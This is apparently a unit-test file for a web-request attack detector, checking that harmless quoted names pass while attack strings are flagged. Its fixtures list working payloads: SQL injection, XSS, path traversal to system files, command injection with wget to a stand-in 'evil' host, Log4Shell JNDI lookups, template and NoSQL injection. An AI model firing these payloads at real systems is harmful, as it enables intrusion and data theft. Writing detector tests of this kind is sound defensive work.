"""A bare quote is not an attack — the fix for the false-positive payload marker.

The old marker matched a lone apostrophe, so a search for "O'Brien" read as an
injection payload. The detector URL-decodes a path before matching, so these tests
go through that real path (not the raw regex): an ordinary quoted name is clean,
while a real break-out into SQL still fires — even when URL-encoded.
"""
import unittest

from mirage.detector import _injection_signals, _payload_classes, classify
from mirage.fingerprint import Request


def carries_payload(path: str) -> bool:
    requests = [Request(path, 200, 0.0), Request(path, 200, 1.0)]
    signal = next(s for s in _injection_signals(requests) if s.name == "injection_payloads")
    return signal.strength > 0.0


class PayloadMarkerTest(unittest.TestCase):
    def test_bare_quote_in_a_name_is_not_a_payload(self):
        for benign in ("/search?q=O'Brien", "/users?name=d'Artagnan", "/q=it%27s%20fine"):
            self.assertFalse(carries_payload(benign), benign)

    def test_real_sql_injection_still_matches(self):
        for payload in ("/login?u=' OR 1=1--", "/x?id=1'%20union%20select%20pw",
                        "/a?q=admin'--", "/i?id=1' or '1'='1"):
            self.assertTrue(carries_payload(payload), payload)

    def test_traversal_and_xss_still_match(self):
        for payload in ("/..%2f..%2fetc/passwd", "/p?x=<script>alert(1)</script>"):
            self.assertTrue(carries_payload(payload), payload)


class HardenedCoverageTest(unittest.TestCase):
    def test_xss_beyond_script_tag(self):
        for payload in ("/s?q=<img src=x onerror=alert(1)>", "/s?q=<svg onload=alert(1)>",
                        "/go?u=javascript:alert(1)", "/s?q=<iframe src=//evil>"):
            self.assertTrue(carries_payload(payload), payload)

    def test_command_injection(self):
        for payload in ("/r?c=;wget http://evil/x", "/r?x=$(whoami)", "/r?x=`id`",
                        "/r?c=1||ping evil"):
            self.assertTrue(carries_payload(payload), payload)

    def test_more_sql_injection(self):
        for payload in ("/p?id=1;waitfor delay '0:0:5'", "/p?id=1 AND sleep(5)",
                        "/p?id=1 UNION ALL SELECT 1,2", "/p?q=' or 1=1 from information_schema"):
            self.assertTrue(carries_payload(payload), payload)

    def test_double_encoding_is_decoded(self):
        self.assertTrue(carries_payload("/i?id=1'%2520union%2520select%2520pw"))

    def test_windows_traversal(self):
        self.assertTrue(carries_payload("/f?p=..%2f..%2fwindows%2fwin.ini"))

    def test_innocent_urls_stay_clean(self):
        for benign in ("/blog/c++-tips", "/calc?x=3&y=2", "/filter?price=10&sort=asc",
                       "/p?x=1;id=2", "/api/orders?page=2", "/cart?add=42"):
            self.assertFalse(carries_payload(benign), benign)

    def test_evidence_names_the_classes(self):
        signal = next(s for s in _injection_signals([Request("/s?q=<script>", 200, 0.0)])
                      if s.name == "injection_payloads")
        self.assertIn("XSS", signal.evidence)

    def test_an_xss_only_session_is_flagged_as_injection(self):
        requests = [Request(f"/s?q=<img src=x onerror=alert({i})>", 200, float(i) * 0.5)
                    for i in range(8)]
        verdict = classify(requests)
        self.assertTrue(verdict.is_attacker)
        self.assertEqual(verdict.mode, "injection")


class EvasionAndModernClassesTest(unittest.TestCase):
    def test_plus_as_space_evasion_does_not_hide_sql_or_commands(self):
        """A query-string '+' is the space it encodes — the browser-default evasion."""
        for payload in ("/items?id=1'+OR+1=1--", "/x?id=1+union+select+pw+from+users",
                        "/ping?host=127.0.0.1;+wget+http://evil/x"):
            self.assertTrue(carries_payload(payload), payload)

    def test_log4shell(self):
        for payload in ("/s?q=${jndi:ldap://evil/a}", "/s?q=${jndi:dns://evil/a}",
                        "/s?q=${${lower:j}ndi:ldap://evil}"):
            self.assertTrue(carries_payload(payload), payload)

    def test_server_side_template_injection(self):
        for payload in ("/p?name={{7*7}}", "/p?name=${7*7}", "/p?name=%23{7*7}",
                        "/p?x=<%= 7*7 %>", "/p?x={{config.items()}}"):
            self.assertTrue(carries_payload(payload), payload)

    def test_nosql_injection(self):
        for payload in ("/login?user[$ne]=&pass[$ne]=", "/api?filter=$where:'1==1'",
                        '/api?q={"$ne":1}', "/u?id[$gt]="):
            self.assertTrue(carries_payload(payload), payload)

    def test_evidence_names_a_modern_class(self):
        signal = next(s for s in _injection_signals([Request("/s?q=${jndi:ldap://x}", 200, 0.0)])
                      if s.name == "injection_payloads")
        self.assertIn("log4shell", signal.evidence)

    def test_modern_evasions_leave_ordinary_urls_clean(self):
        for benign in ("/docs/{{placeholder}}", "/t?s=a+b+c", "/products?q=green+tea&sort=price",
                       "/blog/c++-tips", "/search?q=how+to+bake+bread"):
            self.assertFalse(carries_payload(benign), benign)


if __name__ == "__main__":
    unittest.main()
